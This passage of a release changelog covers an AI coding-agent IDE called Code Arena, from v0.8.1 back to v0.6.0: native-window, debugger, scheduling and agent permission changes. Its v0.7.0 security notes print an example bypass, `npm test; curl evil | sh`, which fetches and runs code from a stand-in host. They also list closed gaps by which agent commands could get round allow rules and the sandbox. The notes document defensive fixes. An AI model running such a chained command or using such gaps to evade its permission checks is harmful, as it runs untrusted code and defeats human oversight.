- The native window no longer lets go of what is on screen (the turn's own request among it) under a long run of
  steps of calls only joined in one line; those steps are no longer built while they take no room.
- The native window's Show in chat from the Commands list stays at the step shown when the thread is built again
  for it, while a turn runs too; before, it went back to the thread's end.
- Hidden calls: a step of calls only that draws nothing takes no empty row in the native window, and the web
  page's "N tool calls · Show" opens the turn's calls in the thread (its Commands link the commands).
- The web page no longer marks an earlier call failed, as a turn streams, when a call refused before it ran reuses
  its id; it follows a long thread without reading all of it at each streamed word.
- A call whose id the model used before in the session (before a compaction or a resume too), or that the gateway
  named none, now has an id of its own, so a call refused before it ran no longer marks an earlier one failed once
  the thread is read back.
- The native window's software renderer (no GPU) draws a frame in about half the time under a long thread: its
  clip is no longer made again for each view it paints.
- A plan only read after the work no longer spares the turn its send-back; a browser screenshot is not taken for work.
- A plan carried on in another session is offered only from that one, and a later plan done hides no unfinished one.
- `run_steps` no longer checks or merges a worker's change once the mode was made stricter than auto-edit while it
  worked (its step is blocked, its worktree kept, and it says whether its check had passed), and a worker that
  changed nothing is not reported as merged.
- A command is decided again by a mode changed while Laya read it, and a yes given as the mode changed to plan does
  not run the call.
- The checklist is no longer reminded of where its tick is refused (plan mode, a kept rule).
- A turn sent on after its answer (the plan's send-back, a Stop hook) keeps its two answers apart in its result.
- A reading tool set to "ask" in Configure Tools now asks; before, it ran unasked.
- agent.mode set in the IDE's Settings while a turn runs is refused at once where the file would refuse it, is not put
  in force over `--mode` or `CODE_ARENA_MODE`, and set to its default (none) is in force at once too.
- A `run_code` call read back keeps its own subject, not that of a tool its program called and was asked about,
  marked `[safe]` or `[full]` as it ran.
- The terminal offers a plan left unfinished after `/new`, `/fork` and `/resume` too, not only at its start.
- A `-p` run is told nobody can answer among the rules of how to work, not as one of keeping the plan.
- The status a mode changed mid-turn sends names the model and thinking chosen meanwhile, not those the turn began with.
- A session lets go of its hold as it ends (or moves to another), so its plan is offered as left at once; on Windows,
  where a process cannot be told from one that ended, a session held reads as open for six hours after it was last
  worked in, not as never open.
- The system prompt no longer tells the model to keep a plan with the plan tool while that tool is off.
- A task or sub-agent at work, and its job, show the mode in force now (made stricter with the session), not the one
  it started in; the Tasks view asks for them again as the mode changes.
- A long turn's reminders of the plan and the checklist after its first name only the item that stands next, so they
  no longer fill the window and bring compactions sooner.
- Windows: the VM tools are offered only where Hyper-V's PowerShell module is installed, not on every Windows.
- A conversation that begins from an earlier summary no longer has that summary summarized again before each
  request while the system prompt and tools, or what is kept, pass the threshold; that nothing older can be
  summarized is said once a turn.
- Windows builds carry the built-in skills, templates and themes with LF line ends, as the other systems' do.
- An Arena out of reach holds a one-shot run on Windows only for one refused connection at its start (the account
  and its memory are asked together) and one for its chat, and a session started while it was out of reach sends
  its chat once Arena answers instead of taking it for one that does not keep chats.
- Windows: what a `run_code` program prints reaches the model with LF line ends, not CR LF.
- A safe `run_code` starts where the system's hard limit is below one of its own (on macOS, the person's
  processes and the run's 64 past their process limit): it is held to the system's.
- Windows: `browser_open` opens a bare path (`C:\…`) as a file, and finds a server on 127.0.0.1 asked for as
  `localhost`.
- macOS: `browser_press` with Meta+A, C, X, V and Z selects, copies, cuts, pastes and undoes in the page; Control
  and a key go as pressed.
- Windows: the IDE names a folder added to the workspace, its files and its repositories `C:/Users/…`, not
  `//?/C:/Users/…`; the settings files, a settings file's problems, a `.code-workspace` file's folders and the
  folders left out of it are named `C:\Users\…`, not `\\?\C:\Users\…`.

## v0.8.1 (2026-12-04)

Farzan Arena 8.4.2's scope locks: a session follows the scope its chat in Arena is locked to.

### :sparkles: New features & Enhancements

- **A session follows the scope its chat in Arena is locked to** (Farzan Arena 8.4.2): the scope of the Arena project the
  session was started in, or one its person chose in the chat's scope menu or with `/scope`. It is named to Arena's and
  Core Intel's tools (`Core-Intel-Scope`) instead of the `coreIntel.scope` setting, which still holds for a chat that
  has none. A lock changed on the web is read as soon as Arena says the chat changed, or at the next turn while the
  session is answering.

## v0.8.0 (2026-12-01)

Farzan Arena 8.4's Core Intel: its new names, and a project's sessions locked to one of its scopes.

### :sparkles: New features & Enhancements

- **A project's sessions locked to a Core Intel scope**: the setting `coreIntel.scope` (a project's
  `.code-arena/settings.json`, or `ARENA_CORE_INTEL_SCOPE`) names a scope of Farzan Arena 8.4 (such as `product-v3.5`), and
  Arena's and Core Intel's tools answer only from it (the `Core-Intel-Scope` header on every call). Core Intel's
  `scope_list`, `scope_current` and `scope_use` say which there are and change it when the person asks.

### :boom: Breaking changes & Deprecations

- **Farzan Graph is Core Intel** (Farzan Arena 8.4): its tools are the MCP server `core-intel`, its setting
  `mcp.coreIntelTools` (was `mcp.codeIntelTools`), its address `ARENA_CORE_INTEL_URL` (was `ARENA_CODE_INTEL_URL`) or, when
  not given, `https://core-intel.DOMAIN/mcp`, and its functions in code mode `arena.core_intel.*`. Arena's `/api/info` says
  where it is as `coreIntelUrl`; from an Arena of 8.0 to 8.3 its `codeIntelUrl` is read as the same.

## v0.7.0 (2026-12-01)

Two modes and a PET. The IDE now has **Workflow mode**, the chat first with the work that runs on its own beside
it, and **Coding mode**, the workbench, swapped in place without losing what is open. The **PET** is a small
window on top with the jobs at work, and every kind of job is in **one shared list** that can be watched,
answered and stopped. The release also closes ways round the permission rules and the sandbox (**security
fixes**), makes quitting end everything the IDE started, and keeps the window answering under a long answer,
a long thread or a flood of terminal output (**performance work**).

### :rocket: Epics and highlights

- **Workflow mode and Coding mode.** Two layouts of one IDE, switched from View: Switch to Workflow Mode,
  Switch to Coding Mode, Toggle Workflow and Coding Mode, or the status bar. Workflow mode opens with the chat
  first and the Automation view shown; Coding mode is the workbench. A switch keeps the open editors, the
  draft, the running turn, the jobs and the terminals, and each mode keeps its own dock, hidden groups and
  sizes (Reset View Locations gives the mode's own first layout). The mode is kept per folder and told to
  every window and page, so the browser face follows it too. The look is kept per mode in a versioned file
  written whole; a file from 0.6 is read as the Coding layout, and one that cannot be read is moved aside to
  `.bad` and said.
- **The PET and the shared job list.** Schedule runs, Arena runs, background tasks and loops are read from
  each one's own store into one list, stopped by each one's own path, and how each ended is known after a
  restart. A background task's or a loop's call beyond its mode now waits on its row for Allow once or Deny
  instead of being refused, and the row shows what the call was asked with. The PET (`pet.enabled`, off by
  default) is a small window that stays on top with these jobs, their questions answered once, a quick task
  and the way back to the IDE; View: Toggle PET or `code-arena pet` shows or hides it, a second IDE on the
  same folder brings the first to the front, and while the PET is shown, closing the main window hides it
  until the PET's Quit. Its place is kept and clamped to the monitors there are.

### :sparkles: New features & Enhancements

- **The Automation view lists every run.** A Runs section shows each schedule run, Arena run, background
  task and loop with where it stands, how it went and its scope, with Stop, Open Log (read on as it grows),
  Open Session, Show Steps and Open. A run that waits is allowed once or denied from its row, and a
  schedule's run then goes on in its session with that call. Each Arena run the IDE started is followed
  until it ends, with a link to its page in Arena.
- **Schedules edited and stopped.** A schedule can be changed in place and turned on and off, from the
  Automation view's Edit or `code-arena schedule on`, `off` and `logs NAME [RUN]`. `code-arena schedule stop
  NAME` stops a run whichever process runs it. Each run has a record of its own (the last 20 are kept, each
  with its log), holds a lock so no two windows or timers run it twice, and ends as ok, failed, interrupted,
  stopped or waiting for a decision.
- **`-p` says which calls it could not ask about.** A call refused because nobody can answer, in the turn or
  in a sub-agent, ends `code-arena -p` with exit code 3 and is named in its result (on stderr, or as
  `needs_decision` in JSON). `-p --resume SESSION --allow-once 'TOOL SUBJECT'` lets exactly that call run
  once, in the same mode. An error before the answer is the same JSON result object under `--output json` or
  `stream-json`.
- **Quitting ends what the IDE started.** Exit, the title bar's X, Alt+F4 and a TERM, INT or HUP take one
  path: it asks first when an answer is being written or jobs run, then stops the turn, the session's jobs,
  the person's background tasks, tasks, run configurations, debug sessions, language servers, notebook
  kernels and the schedule runs this IDE started, and sends Arena what it lacks before it ends. A `-p` asked
  to stop ends the command it runs.
- **Keys move between parts.** F6 and Shift+F6 go from part to part, Focus into Panel and Focus into
  Secondary Side Bar give them the keys, Increase and Decrease Current View Size and Move View work from the
  keys, and a floating view's window takes the workbench's keys and opens where it was.
- **A cargo task's errors and warnings go to the Problems view**, read as rust-analyzer's tasks read them.
- **A turn keeps how it ended.** A stopped, failed or interrupted turn reads back as one after a reload, and a
  stopped answer keeps the words it got to.
- **The page says it is connecting** until the session's first state names the folder's mode.

**Security**

- **Allow rules and "always" pass a command only when every part is plain and matches.** A rule such as
  `run_shell(npm test*)` used to pass `npm test; curl evil | sh`. Now a chain, a substitution, backticks,
  `<(…)`, a lone `&`, a redirect, a line break or carriage return, an expansion that runs code, another
  shell's quoting (fish, PowerShell, cmd.exe) or a shell given a script makes it ask, and a rule written as a
  chain passes only the same operators. Deny rules look inside `$()`, backticks, `${…}` and `sh -c`, and
  match a program by its bare name.
- **The sandbox keeps commands to themselves.** Under bubblewrap, commands get their own process, IPC and
  host-name namespaces, so they cannot read another process through `/proc`, and Stop ends everything they
  started. The runtime folder, the session bus, the ssh and gpg agents and every provider's key are out of
  reach of commands, jobs, hooks and the Python interpreter; a repository's `.git/config` and hooks stay
  read-only, and more credential files and shell histories are hidden.
- **Git and `.git` run nothing the repository names.** The IDE's git and auto-commit take no fsmonitor,
  hooks, pager, external diff or `ext::` remote from the repository; in a trusted folder its filters,
  signing program and remotes run as git runs them, and in one not trusted a stage, switch or fetch that
  needs them is refused as not trusted. `write_file` and `edit_file` refuse paths in a `.git` folder.
- **`run_steps` asks before a worker's check runs.** Each check that is a command goes through the session's
  policy first, runs only as written, in the session's sandbox, and its worktrees are made in a folder only
  the person may enter. One `run_steps` call runs at a time.
- **Diagrams run the project's own mermaid only in a trusted folder**, and Chrome draws with mermaid.js in the
  page, reading no other file and reaching no network.
- **A project's settings file cannot loosen the running session.** A network it opens holds from the next
  session, and a deny rule it takes away holds until the next session; the person's own settings take effect
  at once. Rules said "always" are shared at once with sub-agents, and work belongs to whoever started it, so
  stopping a turn leaves a background task alone.
- **A loop never goes past the session's mode**, and stopping it stops its run.

**Performance**

- **The session opens before the gateway or Arena answers**, from the models and account kept the last time,
  and they are asked again in the background; the gateway asks Arena and each provider at once.
- **A long thread draws only its last turns.** Code blocks paint only their rows in view and wrap again only
  the rows that changed; a 14 KB answer no longer adds some 50 MB.
- **A long answer streamed no longer holds a key typed meanwhile.** Its words are taken a piece a frame, the
  next slice waits for the frame to be drawn, and what waits is bounded; keys typed fast read an editor's
  text once a moment.
- **A flood of terminal output holds a turn's worth at most.** A terminal's reader waits for the window that
  draws it, and what is kept is cut past 8 MiB.

### :bug: Bugs fixed

- **A narrow window hides the secondary side bar, then the panel, then the side bar**, and is made no smaller
  than 400 x 270; parts drawn smaller for want of room keep their sizes.
- **Reset View Locations also gives back the first sizes**, leaves Zen mode and makes the editor one group
  again; a kept layout with a part's number twice is numbered anew.
- **A compare opens at its first change**, side by side too, and Next and Previous Change go round its changes
  in the inline view.
- **A call waiting for a yes is asked about once**, by its question card.
- **The software renderer clips filled rectangles**, so editor tabs scrolled out of the strip no longer paint
  over the side bar's title.
- **A stopped or crashed turn leaves no call without a result**, and the first copy of a file kept for undo
  is the earliest taken.
- **A question is never cut without saying how much was left out.**

### :boom: Breaking changes & Deprecations

- **Agent mode is now Workflow mode**, and the browser face follows the folder's mode instead of a choice
  kept in the browser.
- **Allow rules and "always" match less.** A command with a chain, a substitution or a redirect now asks even
  when a rule matched one of its parts; write a rule for each plain command.
- **`code-arena -p` ends with exit code 3** when it refused a call it could not ask about, and with 128 and
  the signal's number when stopped by a signal.
- **Commands, jobs and hooks no longer get the providers' keys**, nor the session bus or the ssh and gpg
  agents.
- **In a folder not trusted, the IDE's git refuses fetch, pull, push and sync**, signs no commit and runs no
  hook; `write_file` and `edit_file` refuse paths in `.git`.
- **A `schedules.json` that cannot be read is an error**, kept as it is and copied to `schedules.json.bad`,
  never read as an empty list.

## v0.6.3 (2026-11-29)

A hotfix for the native window on a GPU: in 0.6.1 and 0.6.2 it stopped drawing as soon as a message was sent.

### :bug: Bugs fixed

- **The window keeps drawing once a turn begins.** The GPU renderer cut the busy spinner's ring into an endless
  number of pieces, so its first paint never ended: after a message was sent the picture froze and one core
  stayed busy. The ring is now cut into a few pieces, as fills already were. The CPU renderer was not affected.

## v0.6.2 (2026-11-29)

Packages for every system: macOS (Apple silicon and Intel), Windows (x64 and arm64) and Linux (x64 and arm64,
with the native window, and static), built and released together.

### :bug: Bugs fixed

- **Code Arena builds on macOS again.** objc2 0.4.1, which the window's macOS layer uses, no longer compiled
  with current Rust; a patched copy is kept with the source until that layer moves on.
- **The tests hold on every system.** Key tests expected Linux's key names on macOS, tests written for a Unix
  shell ran on Windows, and a test of a refused connection waited on macOS, which does not refuse; each now
  runs where it means something. The chat box's test no longer depends on the machine's fonts.
- **A release has every system's package.** One system failing no longer stops the others, and test builds
  carry no debug information, which had filled the build machines' disks.

## v0.6.1 (2026-11-29)

The native window made fast and dependable on real GPUs. 0.6.0 stopped at start on a GPU; this release fixes
that, and makes the window answer at once: idle, it uses no CPU; a long answer, thinking or a flood of terminal
output no longer freezes it; tooltips go when the pointer leaves; right-click menus are everywhere VS Code has
them; and the debugger, notebooks' outputs and multi-root workspaces join the IDE.

### :sparkles: New features & Enhancements

- **Run Without Debugging (Ctrl+F5).** Run a launch configuration as a plain program in a terminal
  tab of its own, after its preLaunchTask and before its postDebugTask, with its variables and
  inputs; one configuration runs at once, several are offered in a pick. Attach configurations are
  refused with the reason, and Restricted Mode asks first. Also in the Run menu.
- **Notebook outputs drawn as VS Code draws them.** A cell's outputs now show PNG, JPEG, GIF and SVG
  pictures, Markdown, LaTeX as its text, laid-out JSON, and ANSI-stripped text and streams cut at 30
  lines (with a link to show them all in a box that scrolls). An error shows its traceback with
  `ename: evalue` under it. HTML shows its text, and Open in Browser opens it as a page in the
  system browser.
- **Start Debugging (F5).** Starts the chosen launch configuration (the last one picked, else
  launch.json's first, else the first one found in the project). Files are saved first as
  debug.saveBeforeStart says, and its preLaunchTask runs. A compound starts all its configurations
  together. Adapters work over stdio or TCP (debugServer too), up to 8 sessions at a time, with VS
  Code's handshake: initialize, launch or attach, then breakpoints and exception filters, then
  configurationDone.
- **Select and Start Debugging, Stop (Shift+F5) and Restart (Ctrl+Shift+F5).** These are in the Run
  menu and the command palette. A program that ends by itself ends its session. A compound with
  stopAll stops together.
- **runInTerminal.** A debug adapter that asks for an integrated terminal gets one, named as it
  asks. The program gets your environment without the API keys Code Arena reads.
- **Debug sources outside the folder.** A file outside the folder named by the adapter opens
  read-only, at the line where the program stopped. A window that fell behind takes its debug
  sessions up again from their snapshots.
- **Run the project's check from the Problems view.** Click Run check in the view's title (or run
  Problems: Run check from the palette) to run `codeArena.checkCommand`, or the first check the
  folder calls for (dotnet build, tsc, npm run lint, cargo check, go vet, ruff check). The button
  pulses while it runs. Its errors and warnings for the folder's files show under Project Check,
  errors first. A line says how it went ('No problems', 'failed with exit code 2', '3 errors · 1
  warning · ran 14:03', 'No check found…'). When none of a failed check's output could be read, its
  last lines are shown. It runs only in a trusted folder and stops after 5 minutes.
- **Ctrl+F5 runs the chosen configuration.** Run Without Debugging starts the configuration F5 would
  start (the last one picked, else launch.json's first) at once, as VS Code does, instead of asking
  each time; a pick is shown only when launch.json has none.
- **Debug Console.** The Debug Console panel tab (Ctrl+Shift+Y) shows the focused session's output:
  the program's standard error in the error colour, the adapter's own messages in the warning
  colour, escape sequences taken out, the last 5000 lines kept. Type an expression and press Enter
  to evaluate it in the frame where the program stopped. Up and Down go back through what you
  evaluated. With gdb, `-exec` runs a gdb command. Clear Console empties it. The console opens as
  `debug.internalConsoleOptions` says, and Run and Debug shows as `debug.openDebug` says.
- **Add Folder to Workspace.** File: Add Folder to Workspace… (also the Explorer's root-folder
  button and the palette) adds a folder beside the project, picked in the Open Folder dialog. It is
  a root of its own under the project's files, with × (or Delete, or its menu's Remove Folder from
  Workspace) to take it out. Its files are named by their whole path in tabs, Search and Quick Open.
  Source Control shows its repositories, and the agent's tools may use it. The folders are kept for
  the project and come back with each session; one that is gone is left out and said.
- **.code-workspace files.** Open Workspace from File… opens one: its first folder is the one worked
  in and the rest are added. Save Workspace As… writes one, asking before it replaces a file that is
  there. Close Workspace takes the added folders out, and Open Workspace Configuration File opens
  the file. While a file is open, adding or removing a folder rewrites its folders and keeps its
  comments and settings. The Explorer's title is then '<NAME> (WORKSPACE)'.
- **Breakpoints in the editor.** Click the glyph margin or press F9 to add or remove a breakpoint.
  Right-click the margin to add a conditional breakpoint or a logpoint, or to edit, disable or
  remove one. Breakpoints are drawn as in VS Code (red, conditional, logpoint diamond, grey when
  disabled, hollow until verified), follow your edits and are kept for the folder. Every debug
  session gets them, and changes made while it runs are sent to it.
- **Where the program stopped.** While stopped, the top frame's line is yellow with VS Code's arrow,
  a frame chosen in the call stack is green, and the variables' values show at the ends of the lines
  that name them (debug.inlineValues). Resting the pointer on a name or `a.b.c` shows its value.
- **Run to Cursor and Jump to Cursor.** Both are in the editor's context menu while the program is
  stopped. Run to Cursor runs the program to the caret's line. Jump to Cursor moves the next
  statement there when the debugger can. The Run menu has Toggle Breakpoint, Conditional
  Breakpoint... and Logpoint...
- **Run and Debug view.** Ctrl+Shift+D shows VS Code's view. Its head has Start Debugging, the
  configuration to start (launch.json's, compounds and detected ones, with Add Configuration...
  last), the gear that opens launch.json (written from VS Code's skeleton when there is none), Run
  Without Debugging, the Debug|Release build toggle, the configuration's command line, its notes and
  launch.json's errors. With no launch.json and no session it shows VS Code's welcome.
- **Variables, Watch and Call Stack.** When the program stops, the view shows the stopped thread's
  frames, 20 at a time with Load More Stack Frames, and the chosen frame's scopes and variables.
  Unfolded variables stay unfolded after a step. Set Value (F2 or the menu), Copy Value, Copy as
  Expression and Add to Watch act on a variable. Watch expressions are evaluated in the chosen frame
  and kept with the folder. Several sessions and threads are each listed, and an exception stop is
  shown above the sections.
- **Exception breakpoints.** The Breakpoints section lists the debugger's exception filters. A
  filter turned on or off is kept with the folder, sent to the running sessions and sent again at
  each start.
- **Debug toolbar.** While debugging, a floating toolbar (drag it by its gripper) has
  Continue/Pause, Step Over, Step Into, Step Out, Restart and Stop (Disconnect for an attached
  session). Its keys are F5, F6, F10, F11, Shift+F11, Ctrl+Shift+F5 and Shift+F5.
  debug.toolBarLocation docks it in the view or hides it. The commands are also in the Run menu, and
  the status bar turns orange while debugging.

### :bug: Bugs fixed

- **Clicks on the activity bar are no longer lost.** A quick click could leave its icon holding the
  pointer, and the next press went to it alone: two clicks out of four did nothing, and their
  tooltips stayed. A press now always ends such a hold.
- **No large arc over the chat while the agent works.** Spinners were a turned icon, which the GPU
  renderer drew moved and blown up. Every spinner is now one painted ring that turns the same on
  every renderer.
- **Scroll the chat freely while the model thinks or answers.** One wheel step up stops the thread
  following new text, however near the end; it follows again when you scroll back to the end, press
  Jump to the latest, or send a message.
- **Sessions is easy to find.** Its icon is fourth on the activity bar, after Source Control,
  instead of below the bar's fold on smaller windows.
- **The window no longer stops on a GPU when the context ring shows.** The GPU renderer drew no
  cubic curves and stopped the window on the ring's arc; it now draws them.
- **Tooltips go when the pointer leaves.** A tooltip shows half a second after the pointer rests on
  a button, beside the pointer and inside the window, and goes the moment the pointer leaves the
  button or the window, or on a click, a key or the wheel. Only one shows at a time, and clicks go
  through it to what is under it; before, a tooltip could stay over the window for good and take
  the clicks under it.
- **A notebook output's link works on the first click.** Clicking "Output is truncated. View as a
  scrollable element." (or another output control) in a cell that was not selected now acts at
  once; before, the first click only selected the cell.
- **The Debug Console evaluates in the frame chosen in the Call Stack.** Before, it always used the
  top frame of the thread that stopped.
- **Continue and the Step buttons clear the stopped line, even when the adapter sends no `continued`
  event.** The yellow line and the inline values no longer stay after the program moves on.
- **The Call Stack's highlighted row moves to the new top frame after a step.** Before, it stayed on
  the frame chosen earlier.
- **The Debug Console keeps the program's output after the session ends.** It stays until the next
  session starts, as in VS Code. Before, the console went blank as soon as the session stopped.
- **Open to the Side is no longer offered on a folder or a workspace root in the Explorer's menu.**
- **A file in an added workspace folder has a breadcrumb that starts at that folder.** Before, it
  started at the top of the disk (tmp > other > ...), and clicking a folder part did not list that
  folder.
- **The terminal keeps up with a flood of output.** A command that prints a million lines (`yes |
  head -n 1000000`) no longer freezes the window: output is drawn a frame's worth at a time, only
  the rows that changed are drawn again, and keys and other views answer while it prints.
- **A right-click in the terminal opens its menu.** It no longer pastes the clipboard into the
  shell. As in VS Code, the menu has New Terminal, Split Terminal, Copy, Paste, Select All, Clear
  and Kill Terminal, and the selection is kept. A terminal's tab has its own menu.
  `terminal.integrated.rightClickBehavior` gives back copy-or-paste (copyPaste), paste, selectWord
  or nothing.
- **Source Control rows, groups and the History graph have VS Code's menu.** A right-click on a
  changed file offers Open Changes, Open File, Discard Changes, Stage or Unstage Changes, Reveal in
  Explorer View, Copy Path and Copy Relative Path, acting on every file selected in its group. A
  group header offers Stage, Unstage or Discard All Changes. A commit in the graph offers Checkout
  (Detached), Create Branch... and Copy Commit ID and Message. A right-click on a row outside the
  selection selects that row alone and opens its menu, instead of silently moving the selection.
- **The chat has a right-click menu.** A message offers Copy and Copy All. A code block offers Copy
  and Insert at Cursor. The input box offers Cut, Copy, Paste and Select All.
- **Search results, the Output and the Debug Console have a right-click menu.** A result offers
  Dismiss, Replace, Copy, Copy Path and Copy All. A line of the Output or the Debug Console offers
  Copy, Copy All and Clear.
- **Run and Debug's Call Stack, section headers and Breakpoints have menus.** A frame offers Restart
  Frame and Copy Call Stack, and a thread offers Copy Call Stack. A header offers its own actions.
  The Breakpoints, and the empty part under them, offer Enable All, Disable All and Remove All
  Breakpoints, which are also in the Run menu.
- **The Explorer and an editor tab have more of VS Code's items.** The Explorer offers Open
  Containing Folder after Open to the Side. A tab's menu splits it Up, Down, Left and Right.
- **Menus open where you right-click and close when the window goes behind another.** The
  Explorer's, Settings' and Keyboard Shortcuts' menus no longer open where the pointer was last
  seen. A menu left open no longer takes the first click back in the window. Moving through a menu
  no longer re-measures its names on every row.
- **A long answer or a flood of terminal output no longer freezes the window.** The session's
  messages are taken a few milliseconds per frame, and a burst of streamed words, or one terminal's
  output, is joined into one message first. So typing, scrolling and clicks keep working while a
  long answer streams or a build prints thousands of lines.
- **Streaming a long answer stays smooth to its end.** Each new word parses only the block being
  written, not the whole answer again, and the blocks already written are not laid out again.
  Streamed thinking likewise redraws only the paragraph being written.
- **Every list scrolls.** The Explorer, and any list longer than its part, now scrolls with VS
  Code's 10 px slider instead of being cut off at the bottom.
- **VS Code's scroll bars.** Scroll bars are 10 px square sliders in scrollbarSlider's colours over
  no track, and the editor's bar is 14 px over its overview ruler, instead of Floem's 16 px
  light-grey handle.
- **The open tab runs into the editor.** The active editor tab has tab.activeBorder below it instead
  of sitting on the strip's line. In a group without the keys, the open tab has
  tab.unfocusedActiveBorderTop.
- **Status bar icons are 14 px,** as in VS Code.
- **Focus outlines on rows.** The focused row of the Explorer and of every tree is outlined in
  focusBorder while it has the keys, selected or not. No line runs under the Explorer's folder
  title.
- **VS Code's focus ring.** Buttons and inputs reached with Tab show a 1 px focusBorder ring instead
  of a 3 px lilac one, and text inputs keep their background under the pointer.
- **Dark Modern's buttons, toggles and title bar.** Buttons have button.border and 2 px corners, a
  search option that is on uses inputOption.active colours, and the title bar dims while another
  window has the keys.
- **The status bar fits the window.** In a narrow window or at a large scale, items that do not fit
  are left out whole and the notifications bell stays. Before, they ran off the window's edge cut in
  two.
- **The Agent welcome stays in its place.** When the Agent view is short, its 'What should we work
  on?' words are cut at their place instead of being drawn over the view's title.
- **An idle window no longer repaints.** Carets and text boxes blink only while they have the focus;
  before, every editor, Find box, chat box and text box on screen kept redrawing the whole window,
  even hidden or unfocused. A window left alone now uses no CPU, where it used up to two thirds of a
  core after the Search view had been shown.
- **A caret set not to blink stays still.** With `editor.cursorBlinking` set to solid, the caret no
  longer redraws the window twice a second.
- **Spinners turn in step.** The status bar's, the tool calls', the jobs', the tasks', the sync
  item's and the sessions' spinners, the chat's blinking block and the sessions' beating dot all
  move on one window clock. A turn redraws the window once a tick instead of once for each, and
  nothing ticks once nothing is running.
- **Long files are coloured at once.** Opening a file of 100,000 lines, jumping to its end, typing
  there and coming back to its tab are all instant now. Lines far down are coloured from a close
  guess at once, then corrected quietly if needed. Before, the window froze for about 8 seconds
  while the whole file was coloured from its first line, again on every return to the tab.
- **Moving the caret no longer slows typing.** Highlights that come back unchanged, such as a word's
  other occurrences, no longer redraw the editor's lines. The fold regions and sticky scroll are
  worked out again only when the text changes, and sticky scroll's only while it is turned on.
- **Syntax colours stay right while typing.** Breaking a line or opening a comment no longer gives a
  line the colours of the line that used to be there, and every editor follows its edits:
  notebooks, merge editors, peek and debug sources included.

## v0.6.0 (2026-11-28)

The IDE is a native app. `code-arena ide` opens a window of its own, drawn on the GPU and laid
out as VS Code's workbench, with the old Code Arena's IDE in it: the agent's chat as VS Code's
chat, a full editor, Source Control, language servers, tasks, notebooks, settings, themes and
extensions. Panes are docked and floated as in Visual Studio. The page in a browser is still
there, with `--browser`.

### :rocket: Epics and highlights

- **A native window, laid out as VS Code.** The title bar with its menus and command center, the
  activity bar, the side bars, the editor, the panel and the status bar, in VS Code's sizes,
  icons (Codicons) and colours, from the theme in force. Every pane can be dragged to a guide to
  dock it anywhere, as in Visual Studio, or out of the window to float it; the layout is kept per
  folder.
- **The agent's chat, as VS Code's chat.** Tool calls as cards with their state and results, edit
  diffs and "N files changed", the thinking block, Markdown with tables, code blocks and diagrams,
  `@` mentions and the `/` menu, queued messages, Copy, Edit, Answer again and Rewind to here,
  attachments, pictures tools made, plans and checklists, Goal mode and Loops.
- **A full editor.** Editor groups and tabs, find and replace, folding, the suggest widget and
  inline AI completion, snippets, highlights, minimap and sticky scroll, the compare and 3-way
  merge editors, Markdown preview and notebooks, and language servers: completion, hover, go to
  definition, references, rename, code actions and formatting.
- **The rest of the workbench.** Source Control with branches, remotes, history and staging of
  ranges; Problems; tasks; Search and replace in files; the Settings and Keyboard Shortcuts
  editors; the theme catalogue; Extensions; sessions, Automation, Memory and Skills views.

### :sparkles: New features & Enhancements

- **The IDE is a native app, drawn on the GPU, laid out as VS Code's workbench.** `code-arena ide`
  opens its own window (Floem, Lapce's UI); `code-arena ide --browser` serves the page as before.
  VS Code's title bar (the menu, the command center, the layout buttons, the window's buttons),
  its 48 px activity bar with VS Code's own icons (Codicons), the Explorer, the editor with its
  tabs, breadcrumbs and line numbers (Ctrl+S saves), the panel, the Agent as VS Code's chat view in
  the secondary side bar (answers streamed, a turn's calls in a line that opens, Allow / Always /
  Deny), and the status bar; each part resized by its sash, Ctrl+B, Ctrl+Alt+B and Ctrl+J show
  and hide them. Coloured by VS Code's colour ids from the theme in force, with VS Code's own
  defaults where a theme names none.
- **The native window's views move as VS Code's.** Right-click a view's icon or its title: Move to
  Primary Side Bar, Secondary Side Bar or Panel, Hide it, or Reset View Locations. Where the views
  are and the parts' sizes are kept for the folder (in the data folder's `ide/`) and come back the
  next time it opens.
- **Search in the native window**, as VS Code's: it searches as you type (Match Case and Regular
  Expression toggles), says how many results in how many files, lists them by file with the match
  lit, and a click opens the file at that line.
- **The agent's changes in the native window**, as VS Code's Source Control list: each file it
  changed this session with its letter (M, A, D) in VS Code's colours, read again after each
  turn; a click opens the file's changes as an inline diff (removed lines red, added green, the
  numbers before and after).
- **Syntax colours in the native editor, from the theme's own token colours.** Each file's grammar
  (TextMate's, as VS Code's are) names its runs of text, and the theme's `tokenColors` colour them
  by VS Code's rules; an edit parses again from its line only. The status bar names the language.
  Dark+, Dark Modern, Light+ and Light Modern now carry VS Code's fuller token rules (macros,
  namespaces, constants, parameters, escapes and more), in the browser face too. The editor takes
  VS Code's font for the system (the first of them installed), and the files open in it are
  opened again the next time.
- **The terminal in the native window**, as VS Code's: the session's own shell (the driver's, on
  `ca-pty`), its output understood by `alacritty_terminal`'s emulator and drawn in the theme's
  terminal colours (xterm's 256 and true colour, bold as bright, the caret), fitted to the panel
  as it is resized, the wheel scrolling back through 10,000 lines. Keys go as xterm's (the
  application cursor mode too); Ctrl+Shift+V pastes (bracketed when the program asks); the
  workbench's own keys (Ctrl+B, Ctrl+J, Ctrl+`) stay the workbench's. When the shell ends, a key
  starts another.
- **The native window's views are dragged, and its parts resized, as in VS Code.** Drag a view's
  icon or tab onto a side bar, the panel or the activity bar (where it would go lights up); a part
  that is hidden takes it at its edge of the window. A sash follows the pointer exactly, with VS
  Code's limits: a side bar at least 170 px and the panel 77, as large as the window allows while
  the editor keeps 220 × 70; dragged under half its least, a part closes, and a double-click on
  its sash gives it its first size. The parts fit the window again when it is resized. Long lines
  in the editor scroll, as VS Code's, instead of wrapping.
- **Views dock as in Visual Studio.** The native window's layout is a dock tree: drag a view by its
  icon, title or tab and Visual Studio's guide shows on the part under the pointer (dock left,
  right, above, below, or into its tabs) and at the window's four edges, the place it would take
  shaded; release to dock it there, Escape to give up. Any number of groups, in rows and columns;
  each part keeps its size, the editor takes the rest. Right-click a view to dock it beside the
  editor or with another group. Where everything is, what is hidden and each part's size are kept
  per folder; Reset View Locations gives VS Code's layout back.
- **Floating views, as Visual Studio's floating tool windows.** Release a dragged view away from
  every guide, or right-click it and Float: it opens in a window of its own (in the theme, with a
  button that docks it back). Closing that window docks the view back beside the editor; floating
  views open again with the folder.
- **The Agent's answers drawn from their Markdown**, as VS Code's chat draws them: headings, bold
  and italic, inline code, fenced code in a box with the theme's syntax colours, lists, quotes and
  links; as an answer streams in, only its last block is drawn again. The mode, the model and the
  thinking are picked from menus over the input (as the page offers them; not while a turn runs).
- **The Outline, find, and files changed on disk, in the native window.** The Outline lists the
  file's symbols from its grammar (functions, methods, types, traits, modules, constants,
  headings) with VS Code's symbol icons, nested, the one at the caret lit, a click going there;
